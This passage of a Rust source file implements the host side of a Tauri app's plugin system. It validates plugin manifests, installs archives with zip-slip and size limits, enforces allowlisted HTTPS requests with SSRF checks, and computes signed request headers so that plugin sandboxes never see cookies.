//! Host-side foundation for external `.plipx` source plugins.
//!
//! Responsibilities kept strictly inside the native host:
//! - Validate `manifest.json` before installation or activation.
//! - Enforce HTTPS-only, domain-allowlisted, SSRF-protected requests.
//! - Inject cookies strictly by exact `origin` (scheme + host + port).
//! - Compute declarative request signatures (e.g. `SAPISIDHASH`) without
//!   ever exposing plaintext cookies to the plugin sandbox.
//! - Safely install, back up (1 previous version), roll back, and uninstall
//!   plugin archives under `<app_data_dir>/plugins/`.

use crate::http_client::is_blocked_hostname;
use base64::{engine::general_purpose::STANDARD, Engine};
use reqwest::header::{HeaderMap, HeaderName, HeaderValue};
use reqwest::{Method, Url};
use ring::digest;
use rusqlite::{params, OptionalExtension};
use serde::{Deserialize, Serialize};
use serde_json::Value;
use sha2::{Digest, Sha256};
use std::collections::{HashMap, HashSet};
use std::fs::{self, File};
use std::io::{self, Cursor, Read};
use std::path::{Component, Path, PathBuf};
use std::sync::Mutex;
use tauri::{ipc, AppHandle, Manager, State};

const MAX_PLUGIN_ARCHIVE_BYTES: usize = 8 * 1024 * 1024;
const MAX_PLUGIN_REGISTRY_BYTES: usize = 1024 * 1024;
const MAX_PLUGIN_UNPACKED_BYTES: u64 = 16 * 1024 * 1024;
const MAX_PLUGIN_FILES: usize = 128;
const MAX_PLUGIN_ENTRY_BYTES: usize = 2 * 1024 * 1024;
const MAX_PLUGIN_HTTP_BODY_BYTES: usize = 4 * 1024 * 1024;
const MAX_PLUGIN_KV_VALUE_BYTES: usize = 256 * 1024;
const MAX_PLUGIN_KV_KEYS: i64 = 256;
const MAX_PLUGIN_ASSET_BYTES: usize = 2 * 1024 * 1024;
const MAX_PLUGIN_DOWNLOAD_BYTES: usize = 256 * 1024 * 1024;
const MAX_PLUGIN_DOWNLOAD_REDIRECTS: usize = 5;
const MAX_PLUGIN_URL_MATCH_PATTERNS: usize = 32;
const MAX_STAGED_ARCHIVES: usize = 3;

/// Serializes plugin filesystem lifecycle transitions (install / rollback / uninstall).
static LIFECYCLE_LOCK: Mutex<()> = Mutex::new(());

struct StagedArchive {
    bytes: Vec<u8>,
    manifest: SourceManifest,
    order: u64,
}

#[derive(Default)]
struct StagingStore {
    entries: HashMap<String, StagedArchive>,
    next_order: u64,
}

#[derive(Default)]
pub struct PluginStagingState {
    staged: Mutex<StagingStore>,
}

#[derive(Clone, Debug, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct StagedPluginPreview {
    pub stage_id: String,
    pub manifest: SourceManifest,
    pub sha256: String,
    pub size_bytes: usize,
}

#[derive(Clone, Debug, Deserialize, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct SourceManifest {
    pub id: String,
    pub name: String,
    pub version: String,
    pub min_app_version: String,
    pub platforms: Vec<String>,
    pub capabilities: Vec<String>,
    pub domains: Vec<String>,
    #[serde(default)]
    pub asset_domains: Vec<String>,
    #[serde(default)]
    pub url_match_patterns: Vec<String>,
    #[serde(default)]
    pub auth: Option<Value>,
    pub entry: String,
    #[serde(default)]
    pub locales: HashMap<String, HashMap<String, String>>,
}

#[derive(Clone, Debug, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct InstalledPluginInfo {
    pub manifest: SourceManifest,
    pub has_backup: bool,
}

pub fn is_valid_plugin_id(id: &str) -> bool {
    let bytes = id.as_bytes();
    (2..=64).contains(&bytes.len())
        && (bytes[0].is_ascii_lowercase() || bytes[0].is_ascii_digit())
        && !id.contains("..")
        && !id.ends_with('.')
        && !id.ends_with('-')
        && !id.ends_with(".bak")
        && bytes
            .iter()
            .all(|b| b.is_ascii_lowercase() || b.is_ascii_digit() || matches!(b, b'.' | b'_' | b'-'))
}

fn parse_semver_core(value: &str) -> Option<(u64, u64, u64)> {
    let core = value.split('-').next()?;
    let mut parts = core.split('.');
    let major = parts.next()?.parse::<u64>().ok()?;
    let minor = parts.next()?.parse::<u64>().ok()?;
    let patch = parts.next()?.parse::<u64>().ok()?;
    if parts.next().is_some() {
        return None;
    }
    Some((major, minor, patch))
}

fn is_valid_semver(value: &str) -> bool {
    let (core, pre) = match value.split_once('-') {
        Some((c, p)) => (c, Some(p)),
        None => (value, None),
    };
    let parts: Vec<&str> = core.split('.').collect();
    if parts.len() != 3
        || !parts
            .iter()
            .all(|p| !p.is_empty() && p.bytes().all(|b| b.is_ascii_digit()))
    {
        return false;
    }
    match pre {
        None => true,
        Some(p) => {
            !p.is_empty()
                && p.bytes()
                    .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'.' | b'-'))
        }
    }
}

pub fn compare_semver(left: &str, right: &str) -> std::cmp::Ordering {
    let a = parse_semver_core(left).unwrap_or((0, 0, 0));
    let b = parse_semver_core(right).unwrap_or((0, 0, 0));
    a.cmp(&b)
}

pub fn current_plugin_platform() -> &'static str {
    #[cfg(target_os = "ios")]
    {
        "ios"
    }
    #[cfg(target_os = "android")]
    {
        "android"
    }
    #[cfg(not(any(target_os = "ios", target_os = "android")))]
    {
        "desktop"
    }
}

pub fn check_manifest_compatibility(
    manifest: &SourceManifest,
    app_version: &str,
    platform: &str,
) -> Result<(), String> {
    if !manifest.platforms.iter().any(|p| p == platform) {
        return Err("unsupported_platform".into());
    }
    if compare_semver(app_version, &manifest.min_app_version) == std::cmp::Ordering::Less {
        return Err("app_version_too_old".into());
    }
    Ok(())
}

pub fn is_safe_domain_pattern(pattern: &str) -> bool {
    if pattern.is_empty() || pattern.len() > 253 {
        return false;
    }
    let host = pattern.strip_prefix("*.").unwrap_or(pattern);
    let labels: Vec<&str> = host.split('.').collect();
    if labels.len() < 2 {
        return false;
    }
    let Some(tld) = labels.last() else {
        return false;
    };
    if tld.len() < 2 || !tld.bytes().all(|b| b.is_ascii_alphabetic()) {
        return false;
    }
    if is_blocked_hostname(host) {
        return false;
    }
    labels.iter().all(|label| {
        !label.is_empty()
            && label.len() <= 63
            && !label.starts_with('-')
            && !label.ends_with('-')
            && label
                .bytes()
                .all(|b| b.is_ascii_alphanumeric() || b == b'-')
    })
}

pub fn is_valid_url_match_pattern(pattern: &str) -> bool {
    if pattern.is_empty() || pattern.len() > 256 {
        return false;
    }
    let Some(rest) = pattern.strip_prefix("https://") else {
        return false;
    };
    let Some((host, path)) = rest.split_once('/') else {
        return false;
    };
    if host.is_empty()
        || !is_safe_domain_pattern(host)
        || path
            .bytes()
            .any(|b| b < 0x20 || b == 0x7f || b.is_ascii_whitespace())
    {
        return false;
    }
    true
}

fn validate_manifest_auth(auth: &Value) -> Result<(), String> {
    let obj = auth
        .as_object()
        .ok_or_else(|| "invalid_plugin_auth".to_owned())?;
    let kind = obj
        .get("type")
        .and_then(|v| v.as_str())
        .ok_or_else(|| "invalid_plugin_auth".to_owned())?;
    match kind {
        "none" => Ok(()),
        "form" => {
            let fields = obj
                .get("fields")
                .and_then(|v| v.as_array())
                .ok_or_else(|| "invalid_plugin_auth".to_owned())?;
            if fields.is_empty() || fields.len() > 16 {
                return Err("invalid_plugin_auth".into());
            }
            for field in fields {
                let fobj = field
                    .as_object()
                    .ok_or_else(|| "invalid_plugin_auth".to_owned())?;
                let name = fobj
                    .get("name")
                    .and_then(|v| v.as_str())
                    .map(str::trim)
                    .unwrap_or("");
                let label = fobj
                    .get("label")
                    .and_then(|v| v.as_str())
                    .map(str::trim)
                    .unwrap_or("");
                let ftype = fobj.get("type").and_then(|v| v.as_str()).unwrap_or("");
                if name.is_empty()
                    || name.len() > 64
                    || label.is_empty()
                    || label.len() > 128
                    || !matches!(ftype, "text" | "email" | "password")
                {
                    return Err("invalid_plugin_auth".into());
                }
            }
            Ok(())
        }
        "webview-cookies" => {
            let login_raw = obj
                .get("loginUrl")
                .and_then(|v| v.as_str())
                .map(str::trim)
                .ok_or_else(|| "invalid_plugin_auth".to_owned())?;
            let login_url =
                Url::parse(login_raw).map_err(|_| "invalid_plugin_auth".to_owned())?;
            if !is_safe_public_https_url(&login_url) {
                return Err("invalid_plugin_auth".into());
            }
            let Some(login_host) = login_url.host_str() else {
                return Err("invalid_plugin_auth".into());
            };
            if !is_safe_domain_pattern(login_host.trim_end_matches('.')) {
                return Err("invalid_plugin_auth".into());
            }
            let cookie_domains = obj
                .get("cookieDomains")
                .and_then(|v| v.as_array())
                .ok_or_else(|| "invalid_plugin_auth".to_owned())?;
            if cookie_domains.is_empty() || cookie_domains.len() > 32 {
                return Err("invalid_plugin_auth".into());
            }
            for domain in cookie_domains {
                let Some(raw) = domain.as_str() else {
                    return Err("invalid_plugin_auth".into());
                };
                if !is_safe_domain_pattern(raw.trim().trim_start_matches('.')) {
                    return Err("invalid_plugin_auth".into());
                }
            }
            let signed_in = obj
                .get("signedInCookies")
                .and_then(|v| v.as_array())
                .ok_or_else(|| "invalid_plugin_auth".to_owned())?;
            if signed_in.is_empty() || signed_in.len() > 32 {
                return Err("invalid_plugin_auth".into());
            }
            for cookie_name in signed_in {
                let Some(name) = cookie_name.as_str() else {
                    return Err("invalid_plugin_auth".into());
                };
                if !crate::plugin_secrets::is_valid_cookie_name(name) {
                    return Err("invalid_plugin_auth".into());
                }
            }
            if let Some(flag) = obj.get("allowBrowserCookieImport") {
                if !flag.is_boolean() {
                    return Err("invalid_plugin_auth".into());
                }
            }
            Ok(())
        }
        _ => Err("invalid_plugin_auth".into()),
    }
}

pub fn is_safe_relative_path(rel: &str) -> bool {
    if rel.is_empty() || rel.len() > 160 || rel.contains('\\') || rel.contains('\0') {
        return false;
    }
    let path = Path::new(rel);
    !path.is_absolute()
        && path
            .components()
            .all(|c| matches!(c, Component::Normal(_)))
}

fn skip_to_line_terminator(code: &str, start: usize) -> usize {
    for (offset, ch) in code[start..].char_indices() {
        if matches!(ch, '\n' | '\r' | '\u{2028}' | '\u{2029}') {
            return start + offset + ch.len_utf8();
        }
    }
    code.len()
}

/// Mirrors `findForbiddenPluginSyntax` in `src/core/plugins/sandboxRunner.ts`:
/// rejects `import(...)` and `import.meta` (including spread syntax `...import(`,
/// all ECMAScript line terminators, and Annex B HTML comments `<!--` / `-->`),
/// while allowing single-dot property access (`obj.import(...)`) and identifiers
/// (`reimport(...)`, `importer`).
pub fn has_forbidden_import_syntax(code: &str) -> bool {
    let bytes = code.as_bytes();
    let needle = b"import";
    if bytes.len() < needle.len() + 1 {
        return false;
    }
    let mut i = 0;
    while i + needle.len() < bytes.len() {
        if &bytes[i..i + needle.len()] == needle {
            let boundary_ok = i == 0 || {
                let prev = bytes[i - 1];
                let is_single_dot_property = prev == b'.' && (i < 2 || bytes[i - 2] != b'.');
                !prev.is_ascii_alphanumeric()
                    && !matches!(prev, b'_' | b'$')
                    && !is_single_dot_property
            };
            if boundary_ok {
                let mut j = i + needle.len();
                loop {
                    // Skip whitespace (ASCII and Unicode) and JS comments.
                    while j < bytes.len() {
                        if bytes[j].is_ascii_whitespace() {
                            j += 1;
                        } else if let Some(ch) =
                            code[j..].chars().next().filter(|c| c.is_whitespace() || *c == '\u{feff}')
                        {
                            j += ch.len_utf8();
                        } else {
                            break;
                        }
                    }
                    if bytes[j..].starts_with(b"/*") {
                        if let Some(end) = code[j + 2..].find("*/") {
                            j = j + 2 + end + 2;
                            continue;
                        }
                        j = bytes.len();
                        break;
                    }
                    if bytes[j..].starts_with(b"//") {
                        j = skip_to_line_terminator(code, j + 2);
                        continue;
                    }
                    if bytes[j..].starts_with(b"<!--") {
                        j = skip_to_line_terminator(code, j + 4);
                        continue;
                    }
                    if bytes[j..].starts_with(b"-->") {
                        j = skip_to_line_terminator(code, j + 3);
                        continue;
                    }
                    break;
                }
                if j < bytes.len() && matches!(bytes[j], b'(' | b'.') {
                    return true;
                }
            }
        }
        i += 1;
    }
    false
}

fn validate_entry_source(source: &str) -> Result<(), String> {
    if has_forbidden_import_syntax(source) {
        return Err("plugin_forbidden_syntax".into());
    }
    Ok(())
}

fn read_and_validate_entry_file(entry_path: &Path) -> Result<String, String> {
    let meta = fs::metadata(entry_path).map_err(|_| "missing_plugin_entry".to_owned())?;
    if !meta.is_file() || meta.len() as usize > MAX_PLUGIN_ENTRY_BYTES {
        return Err("invalid_plugin_entry".into());
    }
    let source = fs::read_to_string(entry_path).map_err(|_| "invalid_plugin_entry".to_owned())?;
    validate_entry_source(&source)?;
    Ok(source)
}

fn is_valid_capability(value: &str) -> bool {
    matches!(
        value,
        "book-search"
            | "book-download"
            | "media-resolve"
            | "media-collection"
            | "media-subtitles"
    )
}

fn is_valid_platform(value: &str) -> bool {
    matches!(value, "desktop" | "android" | "ios" | "web")
}

pub fn validate_manifest(manifest: SourceManifest) -> Result<SourceManifest, String> {
    if !is_valid_plugin_id(&manifest.id) {
        return Err("invalid_plugin_id".into());
    }
    if manifest.name.trim().is_empty() {
        return Err("invalid_plugin_name".into());
    }
    if !is_valid_semver(&manifest.version) || !is_valid_semver(&manifest.min_app_version) {
        return Err("invalid_plugin_version".into());
    }
    if manifest.platforms.is_empty() || !manifest.platforms.iter().all(|p| is_valid_platform(p)) {
        return Err("invalid_plugin_platforms".into());
    }
    if manifest.capabilities.is_empty()
        || !manifest.capabilities.iter().all(|c| is_valid_capability(c))
    {
        return Err("invalid_plugin_capabilities".into());
    }
    if manifest.domains.is_empty() || !manifest.domains.iter().all(|d| is_safe_domain_pattern(d)) {
        return Err("invalid_plugin_domains".into());
    }
    if !manifest
        .asset_domains
        .iter()
        .all(|d| is_safe_domain_pattern(d))
    {
        return Err("invalid_plugin_asset_domains".into());
    }
    if manifest.url_match_patterns.len() > MAX_PLUGIN_URL_MATCH_PATTERNS
        || !manifest
            .url_match_patterns
            .iter()
            .all(|p| is_valid_url_match_pattern(p))
    {
        return Err("invalid_plugin_url_match_patterns".into());
    }
    if let Some(ref auth) = manifest.auth {
        validate_manifest_auth(auth)?;
    }
    if !is_safe_relative_path(&manifest.entry) {
        return Err("invalid_plugin_entry".into());
    }
    Ok(manifest)
}

fn host_matches_pattern(host: &str, pattern: &str) -> bool {
    let host = host.trim_end_matches('.').to_ascii_lowercase();
    let pattern = pattern.trim_end_matches('.').to_ascii_lowercase();
    if let Some(suffix) = pattern.strip_prefix("*.") {
        host.ends_with(&format!(".{suffix}"))
    } else {
        host == pattern
    }
}

/// Enforce HTTPS-only, no embedded credentials, no private/loopback SSRF targets,
/// and exact or `*.wildcard` allowlist matching.
pub fn is_https_url_allowed(raw_url: &str, allowed_domains: &[String]) -> bool {
    let Ok(parsed) = Url::parse(raw_url) else {
        return false;
    };
    if parsed.scheme() != "https" || !parsed.username().is_empty() || parsed.password().is_some() {
        return false;
    }
    let Some(host) = parsed.host_str() else {
        return false;
    };
    let lower = host.trim_end_matches('.').to_ascii_lowercase();
    if is_blocked_hostname(&lower) {
        return false;
    }
    allowed_domains
        .iter()
        .any(|pattern| is_safe_domain_pattern(pattern) && host_matches_pattern(&lower, pattern))
}

/// Inject cookies strictly when scheme, host, and port match exactly.
pub fn should_inject_cookie(request_url: &str, cookie_origin: &str) -> bool {
    let (Ok(req), Ok(origin)) = (Url::parse(request_url), Url::parse(cookie_origin)) else {
        return false;
    };
    req.scheme() == "https"
        && origin.scheme() == "https"
        && req.origin().ascii_serialization() == origin.origin().ascii_serialization()
}

/// Compute `SAPISIDHASH <ts>_<sha1>` on the host side so plaintext cookies never enter the sandbox.
pub fn compute_sapisidhash(sapisid: &str, origin: &str, timestamp_secs: u64) -> String {
    let payload = format!("{timestamp_secs} {sapisid} {origin}");
    let hash = digest::digest(&digest::SHA1_FOR_LEGACY_USE_ONLY, payload.as_bytes());
    let mut hex = String::with_capacity(hash.as_ref().len() * 2);
    for byte in hash.as_ref() {
        use std::fmt::Write;
        let _ = write!(&mut hex, "{byte:02x}");
    }
    format!("SAPISIDHASH {timestamp_secs}_{hex}")
}

pub fn plugins_root(app: &AppHandle) -> Result<PathBuf, String> {
    let base = app
        .path()
        .app_data_dir()
        .map_err(|e| format!("无法获取应用数据目录: {e}"))?;
    Ok(base.join("plugins"))
}

pub fn resolve_plugin_file(root: &Path, plugin_id: &str, rel_path: &str) -> Result<PathBuf, String> {
    if !is_valid_plugin_id(plugin_id) {
        return Err("invalid_plugin_id".into());
    }
    if !is_safe_relative_path(rel_path) {
        return Err("invalid_plugin_path".into());
    }
    Ok(root.join(plugin_id).join(rel_path))
}

fn read_manifest_from_dir(dir: &Path) -> Result<SourceManifest, String> {
    let raw = fs::read_to_string(dir.join("manifest.json"))
        .map_err(|_| "missing_plugin_manifest".to_owned())?;
    let parsed: SourceManifest =
        serde_json::from_str(&raw).map_err(|_| "invalid_plugin_manifest".to_owned())?;
    validate_manifest(parsed)
}

pub(crate) fn list_plugins_in_root(root: &Path) -> Result<Vec<InstalledPluginInfo>, String> {
    if !root.exists() {
        return Ok(Vec::new());
    }
    let mut items = Vec::new();
    for entry in fs::read_dir(root).map_err(|e| e.to_string())? {
        let entry = entry.map_err(|e| e.to_string())?;
        let name = entry.file_name().to_string_lossy().into_owned();
        if !entry.path().is_dir() || !is_valid_plugin_id(&name) || name.ends_with(".bak") {
            continue;
        }
        if let Ok(manifest) = read_manifest_from_dir(&entry.path()) {
            let backup_dir = root.join(format!("{}.bak", manifest.id));
            items.push(InstalledPluginInfo {
                manifest,
                has_backup: backup_dir.is_dir(),
            });
        }
    }
    items.sort_by(|a, b| a.manifest.id.cmp(&b.manifest.id));
    Ok(items)
}

#[tauri::command]
pub fn plugin_list(app: AppHandle) -> Result<Vec<InstalledPluginInfo>, String> {
    let root = plugins_root(&app)?;
    list_plugins_in_root(&root)
}

fn install_zip_into_root_checked(
    root: &Path,
    bytes: Vec<u8>,
    expected: Option<(&str, &str)>,
    compat: Option<(&str, &str)>,
) -> Result<SourceManifest, String> {
    if bytes.is_empty() || bytes.len() > MAX_PLUGIN_ARCHIVE_BYTES {
        return Err("invalid_plugin_archive_size".into());
    }
    let _lifecycle_guard = LIFECYCLE_LOCK
        .lock()
        .map_err(|_| "lifecycle_lock_error".to_owned())?;
    fs::create_dir_all(root).map_err(|e| e.to_string())?;

    let mut archive = zip::ZipArchive::new(Cursor::new(bytes))
        .map_err(|_| "invalid_plugin_archive".to_owned())?;
    if archive.is_empty() || archive.len() > MAX_PLUGIN_FILES {
        return Err("invalid_plugin_archive_entries".into());
    }

    let staging = root.join(format!(".staging-{}", uuid::Uuid::new_v4()));
    fs::create_dir_all(&staging).map_err(|e| e.to_string())?;
    let result = (|| -> Result<SourceManifest, String> {
        let mut total_unpacked: u64 = 0;
        let mut seen_lower: HashSet<String> = HashSet::new();
        let mut exact_names: HashSet<String> = HashSet::new();
        for index in 0..archive.len() {
            let mut file = archive
                .by_index(index)
                .map_err(|_| "invalid_plugin_archive".to_owned())?;
            if file.is_symlink()
                || file
                    .unix_mode()
                    .is_some_and(|m| (m & 0o170000) == 0o120000)
            {
                return Err("invalid_plugin_archive".into());
            }
            if file.is_dir() {
                continue;
            }
            let name = file
                .name()
                .map_err(|_| "invalid_plugin_path".to_owned())?
                .into_owned();
            if !is_safe_relative_path(&name) {
                return Err("invalid_plugin_path".into());
            }
            if !seen_lower.insert(name.to_ascii_lowercase()) {
                return Err("duplicate_plugin_path".into());
            }
            let target = staging.join(&name);
            if let Some(parent) = target.parent() {
                fs::create_dir_all(parent).map_err(|e| e.to_string())?;
            }
            let mut out = File::create(&target).map_err(|e| e.to_string())?;
            let remaining = MAX_PLUGIN_UNPACKED_BYTES
                .saturating_sub(total_unpacked)
                .saturating_add(1);
            let mut limited = (&mut file).take(remaining);
            let written = io::copy(&mut limited, &mut out).map_err(|e| e.to_string())?;
            total_unpacked = total_unpacked.saturating_add(written);
            if total_unpacked > MAX_PLUGIN_UNPACKED_BYTES {
                return Err("plugin_archive_too_large".into());
            }
            exact_names.insert(name);
        }
        if !exact_names.contains("manifest.json") {
            return Err("missing_plugin_manifest".into());
        }
        let manifest = read_manifest_from_dir(&staging)?;
        if let Some((expected_id, expected_version)) = expected {
            if manifest.id != expected_id || manifest.version != expected_version {
                return Err("staged_plugin_mismatch".into());
            }
        }
        if let Some((app_version, platform)) = compat {
            check_manifest_compatibility(&manifest, app_version, platform)?;
        }
        if !exact_names.contains(&manifest.entry) {
            return Err("missing_plugin_entry".into());
        }
        read_and_validate_entry_file(&staging.join(&manifest.entry))?;
        let dest = root.join(&manifest.id);
        let backup = root.join(format!("{}.bak", manifest.id));
        if backup.exists() {
            fs::remove_dir_all(&backup).map_err(|e| e.to_string())?;
        }
        if dest.exists() {
            fs::rename(&dest, &backup).map_err(|e| e.to_string())?;
        }
        if let Err(err) = fs::rename(&staging, &dest) {
            if backup.exists() {
                let _ = fs::rename(&backup, &dest);
            }
            return Err(err.to_string());
        }
        Ok(manifest)
    })();
    if result.is_err() && staging.exists() {
        let _ = fs::remove_dir_all(&staging);
    }
    result
}

#[cfg(test)]
fn install_zip_into_root(root: &Path, bytes: Vec<u8>) -> Result<SourceManifest, String> {
    install_zip_into_root_checked(root, bytes, None, None)
}

fn sha256_hex(bytes: &[u8]) -> String {
    let digest = Sha256::digest(bytes);
    let mut hex = String::with_capacity(64);
    for byte in digest {
        use std::fmt::Write;
        let _ = write!(&mut hex, "{byte:02x}");
    }
    hex
}

fn inspect_zip_manifest(bytes: &[u8]) -> Result<(SourceManifest, String), String> {
    if bytes.is_empty() || bytes.len() > MAX_PLUGIN_ARCHIVE_BYTES {
        return Err("invalid_plugin_archive_size".into());
    }
    let mut archive = zip::ZipArchive::new(Cursor::new(bytes))
        .map_err(|_| "invalid_plugin_archive".to_owned())?;
    if archive.is_empty() || archive.len() > MAX_PLUGIN_FILES {
        return Err("invalid_plugin_archive_entries".into());
    }
    let mut total_unpacked: u64 = 0;
    let mut manifest_raw: Option<String> = None;
    let mut seen_lower: HashSet<String> = HashSet::new();
    let mut file_sizes: HashMap<String, u64> = HashMap::new();
    for index in 0..archive.len() {
        let mut file = archive
            .by_index(index)
            .map_err(|_| "invalid_plugin_archive".to_owned())?;
        if file.is_symlink()
            || file
                .unix_mode()
                .is_some_and(|m| (m & 0o170000) == 0o120000)
        {
            return Err("invalid_plugin_archive".into());
        }
        if file.is_dir() {
            continue;
        }
        let name = file
            .name()
            .map_err(|_| "invalid_plugin_path".to_owned())?
            .into_owned();
        if !is_safe_relative_path(&name) {
            return Err("invalid_plugin_path".into());
        }
        if !seen_lower.insert(name.to_ascii_lowercase()) {
            return Err("duplicate_plugin_path".into());
        }
        let remaining = MAX_PLUGIN_UNPACKED_BYTES
            .saturating_sub(total_unpacked)
            .saturating_add(1);
        let mut limited = (&mut file).take(remaining);
        let actual_size = if name == "manifest.json" {
            let mut buf = Vec::new();
            limited
                .read_to_end(&mut buf)
                .map_err(|_| "invalid_plugin_archive".to_owned())?;
            if buf.len() > 256 * 1024 {
                return Err("invalid_plugin_manifest".into());
            }
            let len = buf.len() as u64;
            manifest_raw = Some(
                String::from_utf8(buf).map_err(|_| "invalid_plugin_manifest".to_owned())?,
            );
            len
        } else {
            io::copy(&mut limited, &mut io::sink())
                .map_err(|_| "invalid_plugin_archive".to_owned())?
        };
        total_unpacked = total_unpacked.saturating_add(actual_size);
        if total_unpacked > MAX_PLUGIN_UNPACKED_BYTES {
            return Err("plugin_archive_too_large".into());
        }
        file_sizes.insert(name, actual_size);
    }
    let raw = manifest_raw.ok_or_else(|| "missing_plugin_manifest".to_owned())?;
    let parsed: SourceManifest =
        serde_json::from_str(&raw).map_err(|_| "invalid_plugin_manifest".to_owned())?;
    let manifest = validate_manifest(parsed)?;
    let Some(&entry_size) = file_sizes.get(&manifest.entry) else {
        return Err("missing_plugin_entry".into());
    };
    if entry_size as usize > MAX_PLUGIN_ENTRY_BYTES {
        return Err("invalid_plugin_entry".into());
    }
    {
        let mut entry_file = archive
            .by_name(&manifest.entry)
            .map_err(|_| "missing_plugin_entry".to_owned())?;
        let mut entry_buf = Vec::with_capacity(entry_size as usize);
        (&mut entry_file)
            .take((MAX_PLUGIN_ENTRY_BYTES as u64).saturating_add(1))
            .read_to_end(&mut entry_buf)
            .map_err(|_| "invalid_plugin_entry".to_owned())?;
        if entry_buf.len() > MAX_PLUGIN_ENTRY_BYTES {
            return Err("invalid_plugin_entry".into());
        }
        let entry_source =
            String::from_utf8(entry_buf).map_err(|_| "invalid_plugin_entry".to_owned())?;
        validate_entry_source(&entry_source)?;
    }
    Ok((manifest, sha256_hex(bytes)))
}

pub(crate) fn is_safe_public_https_url(target: &Url) -> bool {
    if target.scheme() != "https" || !target.username().is_empty() || target.password().is_some() {
        return false;
    }
    let Some(host) = target.host_str() else {
        return false;
    };
    !is_blocked_hostname(host)
}

fn stage_bytes(
    state: &PluginStagingState,
    bytes: Vec<u8>,
    expected_sha256: Option<&str>,
    app_version: &str,
    platform: &str,
) -> Result<StagedPluginPreview, String> {
    let (manifest, sha256) = inspect_zip_manifest(&bytes)?;
    check_manifest_compatibility(&manifest, app_version, platform)?;
    if let Some(expected) = expected_sha256.map(str::trim).filter(|s| !s.is_empty()) {
        if !expected.eq_ignore_ascii_case(&sha256) {
            return Err("sha256_mismatch".into());
        }
    }
    let size_bytes = bytes.len();
    let stage_id = uuid::Uuid::new_v4().to_string();
    let mut guard = state.staged.lock().map_err(|_| "staging_error".to_owned())?;
    while guard.entries.len() >= MAX_STAGED_ARCHIVES {
        if let Some(oldest_key) = guard
            .entries
            .iter()
            .min_by_key(|(_, entry)| entry.order)
            .map(|(key, _)| key.clone())
        {
            guard.entries.remove(&oldest_key);
        } else {
            break;
        }
    }
    let order = guard.next_order;
    guard.next_order = guard.next_order.saturating_add(1);
    guard.entries.insert(
        stage_id.clone(),
        StagedArchive {
            bytes,
            manifest: manifest.clone(),
            order,
        },
    );
    Ok(StagedPluginPreview {
        stage_id,
        manifest,
        sha256,
        size_bytes,
    })
}

/// Validate and stage a local `.plipx` archive in memory so the UI can show a permission
/// confirmation dialog before writing anything to disk.
#[tauri::command]
pub fn plugin_stage_zip(
    app: AppHandle,
    state: State<'_, PluginStagingState>,
    bytes: Vec<u8>,
    expected_sha256: Option<String>,
) -> Result<StagedPluginPreview, String> {
    let app_version = app.package_info().version.to_string();
    stage_bytes(
        &state,
        bytes,
        expected_sha256.as_deref(),
        &app_version,
        current_plugin_platform(),
    )
}

async fn fetch_public_https_bytes(
    raw_url: &str,
    max_bytes: usize,
    timeout_secs: u64,
    oversize_error: &'static str,
) -> Result<Vec<u8>, String> {
    let mut current = Url::parse(raw_url.trim()).map_err(|_| "invalid_url".to_owned())?;
    if !is_safe_public_https_url(&current) {
        return Err("invalid_url".into());
    }
    let client = crate::http_client::https_only_no_redirect(10, timeout_secs)
        .map_err(|_| "network".to_owned())?;
    for hop in 0..=MAX_PLUGIN_DOWNLOAD_REDIRECTS {
        let mut response = client
            .get(current.clone())
            .send()
            .await
            .map_err(|err| if err.is_timeout() { "timeout".to_owned() } else { "network".to_owned() })?;
        if response.status().is_redirection() {
            if hop == MAX_PLUGIN_DOWNLOAD_REDIRECTS {
                return Err("download_failed".into());
            }
            let Some(loc) = response
                .headers()
                .get(reqwest::header::LOCATION)
                .and_then(|v| v.to_str().ok())
            else {
                return Err("download_failed".into());
            };
            let next = current.join(loc).map_err(|_| "invalid_url".to_owned())?;
            if !is_safe_public_https_url(&next) {
                return Err("invalid_url".into());
            }
            current = next;
            continue;
        }
        if !response.status().is_success() {
            return Err("download_failed".into());
        }
        if response
            .content_length()
            .is_some_and(|n| n > max_bytes as u64)
        {
            return Err(oversize_error.into());
        }
        let mut bytes = Vec::new();
        while let Some(chunk) = response.chunk().await.map_err(|_| "network".to_owned())? {
            if bytes.len().saturating_add(chunk.len()) > max_bytes {
                return Err(oversize_error.into());
            }
            bytes.extend_from_slice(&chunk);
        }
        return Ok(bytes);
    }
    Err("download_failed".into())
}

/// Download a `.plipx` archive over HTTPS (blocking SSRF targets), verify its manifest and
/// optional SHA-256, and stage it for user permission confirmation.
#[tauri::command]
pub async fn plugin_stage_url(
    app: AppHandle,
    state: State<'_, PluginStagingState>,
    url: String,
    expected_sha256: Option<String>,
) -> Result<StagedPluginPreview, String> {
    let bytes = fetch_public_https_bytes(
        &url,
        MAX_PLUGIN_ARCHIVE_BYTES,
        45,
        "invalid_plugin_archive_size",
    )
    .await?;
    let app_version = app.package_info().version.to_string();
    stage_bytes(
        &state,
        bytes,
        expected_sha256.as_deref(),
        &app_version,
        current_plugin_platform(),
    )
}

/// Fetch a user-subscribed `registry.json` index over public HTTPS (no cookies, 1 MB cap).
#[tauri::command]
pub async fn plugin_fetch_registry(url: String) -> Result<String, String> {
    let bytes = fetch_public_https_bytes(
        &url,
        MAX_PLUGIN_REGISTRY_BYTES,
        15,
        "registry_too_large",
    )
    .await?;
    String::from_utf8(bytes).map_err(|_| "invalid_registry_utf8".to_owned())
}

#[cfg(debug_assertions)]
fn dev_workspace_plugins_dir() -> Option<PathBuf> {
    let dir = Path::new(env!("CARGO_MANIFEST_DIR"))
        .parent()?
        .join("packages")
        .join("plugins");
    dir.is_dir().then_some(dir)
}

/// Debug-only helper allowing `pnpm app:dev` to browse `<workspace>/packages/plugins/registry.json`
/// without weakening production HTTPS/SSRF rules. Compiled out of all release builds.
#[cfg(debug_assertions)]
#[tauri::command]
pub fn plugin_read_dev_registry() -> Result<Option<String>, String> {
    let Some(dir) = dev_workspace_plugins_dir() else {
        return Ok(None);
    };
    let path = dir.join("registry.json");
    if !path.is_file() {
        return Ok(None);
    }
    let bytes = fs::read(&path).map_err(|_| "dev_registry_read_failed".to_owned())?;
    if bytes.len() > MAX_PLUGIN_REGISTRY_BYTES {
        return Err("registry_too_large".to_owned());
    }
    String::from_utf8(bytes)
        .map(Some)
        .map_err(|_| "invalid_registry_utf8".to_owned())
}

/// Debug-only helper staging a `.plipx` archive directly from `<workspace>/packages/plugins/`
/// through the full SHA-256, ZIP-slip, manifest, and syntax verification pipeline.
#[cfg(debug_assertions)]
